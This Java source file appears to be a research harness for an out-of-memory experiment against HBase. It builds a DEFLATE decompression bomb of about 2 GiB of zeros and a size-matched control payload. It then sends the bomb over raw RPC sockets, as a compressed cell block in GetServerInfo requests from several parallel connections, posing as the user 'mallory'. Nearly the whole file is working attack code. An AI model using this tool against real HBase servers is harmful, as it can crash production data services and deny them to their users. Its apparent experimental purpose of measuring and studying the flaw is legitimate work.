// OOM-exp hbase:B3 stage 2 harness: payload maker and raw-RPC attacker (design §2.5).
// Plain java.net.Socket; uses HBase's shaded generated protobuf classes and Hadoop's DefaultCodec.
//
//   --make bomb --D <bytes> --out bomb.bin            DefaultCodec over D zero bytes (1 MiB writes); prints C;
//                                                     verifies by inflating with InflaterInputStream (counts bytes)
//   --make ctl --target <C> --out ctl.bin             DefaultCodec over L bytes of java.util.Random(219), L adjusted
//                                                     until |C_ctl - C| <= 0.1 % (<= 10 iterations)
//   --host H --port P --k K --r R --payload F [--then-ctl ctl.bin] --service AdminService --method GetServerInfo
//     --user mallory --timeout S --log file           attack run
import java.io.*;
import java.net.*;
import java.nio.file.*;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.*;
import java.util.zip.InflaterInputStream;

import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.io.compress.CompressionOutputStream;
import org.apache.hadoop.io.compress.DefaultCodec;
import org.apache.hadoop.hbase.shaded.protobuf.generated.RPCProtos;
import org.apache.hadoop.hbase.shaded.protobuf.generated.AdminProtos;

public class CellBomb {
  static Map<String, String> opts = new HashMap<>();
  static PrintWriter log;

  static synchronized void L(String s) {
    String line = System.currentTimeMillis() + " " + s;
    System.out.println(line);
    if (log != null) { log.println(line); log.flush(); }
  }

  static String o(String k, String d) { String v = opts.get(k); return v == null ? d : v; }

  public static void main(String[] a) throws Exception {
    for (int i = 0; i < a.length; i++) {
      if (a[i].startsWith("--")) {
        String k = a[i].substring(2);
        if (i + 1 < a.length && !a[i + 1].startsWith("--")) { opts.put(k, a[++i]); } else { opts.put(k, "true"); }
      }
    }
    if (opts.containsKey("log")) log = new PrintWriter(new FileWriter(opts.get("log"), true));
    String make = opts.get("make");
    if ("bomb".equals(make)) { makeBomb(); return; }
    if ("ctl".equals(make)) { makeCtl(); return; }
    if ("ctlkv".equals(make)) { makeCtlKv(); return; }
    attack();
  }

  static long compress(OutputStream fileOut, long n, Random rnd) throws IOException {
    DefaultCodec codec = new DefaultCodec();
    codec.setConf(new Configuration());
    CountingOutputStream cos = new CountingOutputStream(fileOut);
    CompressionOutputStream out = codec.createOutputStream(cos);
    byte[] buf = new byte[1 << 20];
    long left = n;
    while (left > 0) {
      int c = (int) Math.min(buf.length, left);
      if (rnd != null) rnd.nextBytes(buf);
      out.write(buf, 0, c);
      left -= c;
    }
    out.finish();
    out.close();
    return cos.count;
  }

  static class CountingOutputStream extends FilterOutputStream {
    long count;
    CountingOutputStream(OutputStream o) { super(o); }
    @Override public void write(int b) throws IOException { out.write(b); count++; }
    @Override public void write(byte[] b, int off, int len) throws IOException { out.write(b, off, len); count += len; }
  }

  static long inflateCount(String f) throws IOException {
    long n = 0;
    byte[] buf = new byte[1 << 20];
    try (InputStream in = new InflaterInputStream(new BufferedInputStream(new FileInputStream(f), 1 << 16))) {
      int r;
      while ((r = in.read(buf)) > 0) n += r;
    }
    return n;
  }

  static void makeBomb() throws Exception {
    long d = Long.parseLong(o("D", "2148532224"));
    String out = o("out", "bomb.bin");
    long t0 = System.currentTimeMillis();
    long c;
    try (OutputStream fo = new BufferedOutputStream(new FileOutputStream(out), 1 << 16)) { c = compress(fo, d, null); }
    long t1 = System.currentTimeMillis();
    long inflated = inflateCount(out);
    long t2 = System.currentTimeMillis();
    L("BOMB D=" + d + " C=" + c + " fileBytes=" + Files.size(Paths.get(out)) + " ratio=" + String.format("%.1f", (double) d / c)
      + " compressMs=" + (t1 - t0) + " verifyInflated=" + inflated + " verifyOK=" + (inflated == d) + " inflateMs=" + (t2 - t1));
  }

  static void makeCtl() throws Exception {
    long target = Long.parseLong(o("target", "2088284"));
    String out = o("out", "ctl.bin");
    long l = target;
    long c = -1;
    for (int it = 1; it <= 10; it++) {
      ByteArrayOutputStream bo = new ByteArrayOutputStream();
      c = compress(bo, l, new Random(219));
      double err = (double) (c - target) / target;
      L("CTL iter=" + it + " L=" + l + " C_ctl=" + c + " err=" + String.format("%.5f", err));
      if (Math.abs(err) <= 0.001) {
        Files.write(Paths.get(out), bo.toByteArray());
        long inflated = inflateCount(out);
        L("CTL DONE L=" + l + " C_ctl=" + c + " target=" + target + " verifyInflated=" + inflated + " verifyOK=" + (inflated == l));
        return;
      }
      l = Math.max(1, l - (c - target));
    }
    throw new IllegalStateException("control payload did not converge");
  }

  // Amendment A1 (2026-12-09): the matched control's inflated bytes must be a valid KeyValueCodec cell block,
  // because the server echoes the request's cell scanner into the GetServerInfo response (ServerCall.setResponse ->
  // CellBlockBuilder.encodeCellsTo) and a raw random block makes that throw and no reply is sent (R0).
  // Cells: row "r<i>", family "f", qualifier "q", ts 1, Put, value = up to 65,536 bytes of java.util.Random(219).
  // The inflated length L is adjusted until the DefaultCodec-compressed length is within 0.1 % of the target C.
  static byte[] kvBlock(long l) throws IOException {
    Random rnd = new Random(219);
    ByteArrayOutputStream bo = new ByteArrayOutputStream((int) l + 1024);
    org.apache.hadoop.hbase.codec.Codec.Encoder enc = new org.apache.hadoop.hbase.codec.KeyValueCodec().getEncoder(bo);
    int i = 0;
    while (bo.size() < l) {
      byte[] row = ("r" + i++).getBytes("UTF-8");
      int overhead = 4 + 4 + 4 + 2 + row.length + 1 + 1 + 1 + 8 + 1;
      long left = l - bo.size() - overhead;
      int vlen = (int) Math.max(1, Math.min(65536, left));
      byte[] v = new byte[vlen];
      rnd.nextBytes(v);
      enc.write(new org.apache.hadoop.hbase.KeyValue(row, "f".getBytes("UTF-8"), "q".getBytes("UTF-8"), 1L,
        org.apache.hadoop.hbase.KeyValue.Type.Put, v));
    }
    enc.flush();
    return bo.toByteArray();
  }

  static void makeCtlKv() throws Exception {
    long target = Long.parseLong(o("target", "2088284"));
    String out = o("out", "ctl.bin");
    long l = target;
    for (int it = 1; it <= 10; it++) {
      byte[] block = kvBlock(l);
      ByteArrayOutputStream bo = new ByteArrayOutputStream();
      DefaultCodec codec = new DefaultCodec();
      codec.setConf(new Configuration());
      CompressionOutputStream co = codec.createOutputStream(bo);
      co.write(block);
      co.finish();
      co.close();
      long c = bo.size();
      double err = (double) (c - target) / target;
      L("CTLKV iter=" + it + " L=" + block.length + " C_ctl=" + c + " err=" + String.format("%.5f", err));
      if (Math.abs(err) <= 0.001) {
        Files.write(Paths.get(out), bo.toByteArray());
        long inflated = inflateCount(out);
        L("CTLKV DONE L=" + block.length + " C_ctl=" + c + " target=" + target + " verifyInflated=" + inflated);
        return;
      }
      l = Math.max(64, l - (c - target));
    }
    throw new IllegalStateException("control payload did not converge");
  }

  // ---------------------------------------------------------------- attack
  static byte[] readFile(String f) throws IOException { return Files.readAllBytes(Paths.get(f)); }

  static void attack() throws Exception {
    final String host = o("host", "localhost");
    final int port = Integer.parseInt(o("port", "16020"));
    final int k = Integer.parseInt(o("k", "1"));
    final int r = Integer.parseInt(o("r", "1"));
    final byte[] payload = readFile(o("payload", "bomb.bin"));
    final byte[] ctl = opts.containsKey("then-ctl") ? readFile(o("then-ctl", "ctl.bin")) : null;
    final String service = o("service", "AdminService");
    final String method = o("method", "GetServerInfo");
    final String user = o("user", "mallory");
    final long timeoutMs = Long.parseLong(o("timeout", "300")) * 1000L;
    final int expected = r + (ctl != null ? 1 : 0);
    L("ATTACK host=" + host + " port=" + port + " k=" + k + " r=" + r + " payloadBytes=" + payload.length
      + " thenCtlBytes=" + (ctl == null ? 0 : ctl.length) + " service=" + service + " method=" + method + " user=" + user
      + " timeoutS=" + timeoutMs / 1000);

    RPCProtos.ConnectionHeader ch = RPCProtos.ConnectionHeader.newBuilder()
      .setUserInfo(RPCProtos.UserInformation.newBuilder().setEffectiveUser(user).build())
      .setServiceName(service)
      .setCellBlockCodecClass("org.apache.hadoop.hbase.codec.KeyValueCodec")
      .setCellBlockCompressorClass("org.apache.hadoop.io.compress.DefaultCodec")
      .build();
    final byte[] chBytes = ch.toByteArray();
    final byte[] param = AdminProtos.GetServerInfoRequest.newBuilder().build().toByteArray();

    final Socket[] socks = new Socket[k];
    final DataOutputStream[] outs = new DataOutputStream[k];
    for (int i = 0; i < k; i++) {
      Socket s = new Socket();
      s.setTcpNoDelay(true);
      s.connect(new InetSocketAddress(host, port), 10000);
      socks[i] = s;
      DataOutputStream out = new DataOutputStream(new BufferedOutputStream(s.getOutputStream(), 1 << 16));
      out.write(new byte[] { 'H', 'B', 'a', 's', 0, 80 });
      out.writeInt(chBytes.length);
      out.write(chBytes);
      out.flush();
      outs[i] = out;
      L("CONN " + i + " connected local=" + s.getLocalPort() + " headerBytes=" + chBytes.length);
    }

    final AtomicInteger framesSent = new AtomicInteger(), ok = new AtomicInteger(), resets = new AtomicInteger();
    final ConcurrentHashMap<String, AtomicInteger> exc = new ConcurrentHashMap<>();
    final CountDownLatch done = new CountDownLatch(k);
    final CountDownLatch go = new CountDownLatch(1);

    for (int i = 0; i < k; i++) {
      final int ci = i;
      Thread rd = new Thread(() -> {
        int got = 0;
        try {
          DataInputStream in = new DataInputStream(new BufferedInputStream(socks[ci].getInputStream(), 1 << 16));
          while (got < expected) {
            int len = in.readInt();
            byte[] b = new byte[len];
            in.readFully(b);
            ByteArrayInputStream bi = new ByteArrayInputStream(b);
            RPCProtos.ResponseHeader rh = RPCProtos.ResponseHeader.parseDelimitedFrom(bi);
            got++;
            if (rh.hasException()) {
              RPCProtos.ExceptionResponse e = rh.getException();
              exc.computeIfAbsent(e.getExceptionClassName(), x -> new AtomicInteger()).incrementAndGet();
              String st = e.getStackTrace();
              if (st.length() > 200) st = st.substring(0, 200);
              L("REPLY conn=" + ci + " call=" + rh.getCallId() + " EXC " + e.getExceptionClassName() + " len=" + len + " :: "
                + st.replace('\n', '|'));
            } else {
              ok.incrementAndGet();
              L("REPLY conn=" + ci + " call=" + rh.getCallId() + " OK len=" + len);
            }
          }
        } catch (EOFException e) {
          resets.incrementAndGet();
          L("EOF conn=" + ci + " after " + got + " replies");
        } catch (IOException e) {
          resets.incrementAndGet();
          L("RESET conn=" + ci + " after " + got + " replies: " + e);
        } finally {
          done.countDown();
        }
      }, "reader-" + i);
      rd.setDaemon(true);
      rd.start();

      Thread wr = new Thread(() -> {
        try {
          go.await();
          for (int j = 0; j < expected; j++) {
            byte[] body = (j < r) ? payload : ctl;
            RPCProtos.RequestHeader rh = RPCProtos.RequestHeader.newBuilder().setCallId(j).setMethodName(method)
              .setRequestParam(true).setCellBlockMeta(RPCProtos.CellBlockMeta.newBuilder().setLength(body.length).build())
              .build();
            ByteArrayOutputStream hb = new ByteArrayOutputStream();
            rh.writeDelimitedTo(hb);
            AdminProtos.GetServerInfoRequest.newBuilder().build().writeDelimitedTo(hb);
            byte[] h = hb.toByteArray();
            int total = h.length + body.length;
            if (j == 0) L("FIRST conn=" + ci + " frameLen=" + total);
            outs[ci].writeInt(total);
            outs[ci].write(h);
            outs[ci].write(body);
            outs[ci].flush();
            framesSent.incrementAndGet();
            if (j == expected - 1) L("LAST conn=" + ci + " frames=" + expected + " frameLen=" + total);
          }
        } catch (Exception e) {
          L("WRITEFAIL conn=" + ci + " " + e);
        }
      }, "writer-" + i);
      wr.setDaemon(true);
      wr.start();
    }
    Thread.sleep(2000);
    L("LATCH release k=" + k + " r=" + r + " paramBytes=" + param.length);
    go.countDown();
    boolean all = done.await(timeoutMs, TimeUnit.MILLISECONDS);
    L("SUMMARY allDone=" + all + " framesSent=" + framesSent.get() + " ok=" + ok.get() + " exceptions=" + exc + " resets="
      + resets.get());
    for (Socket s : socks) { try { s.close(); } catch (Exception e) { } }
    if (log != null) log.close();
    System.exit(0);
  }
}
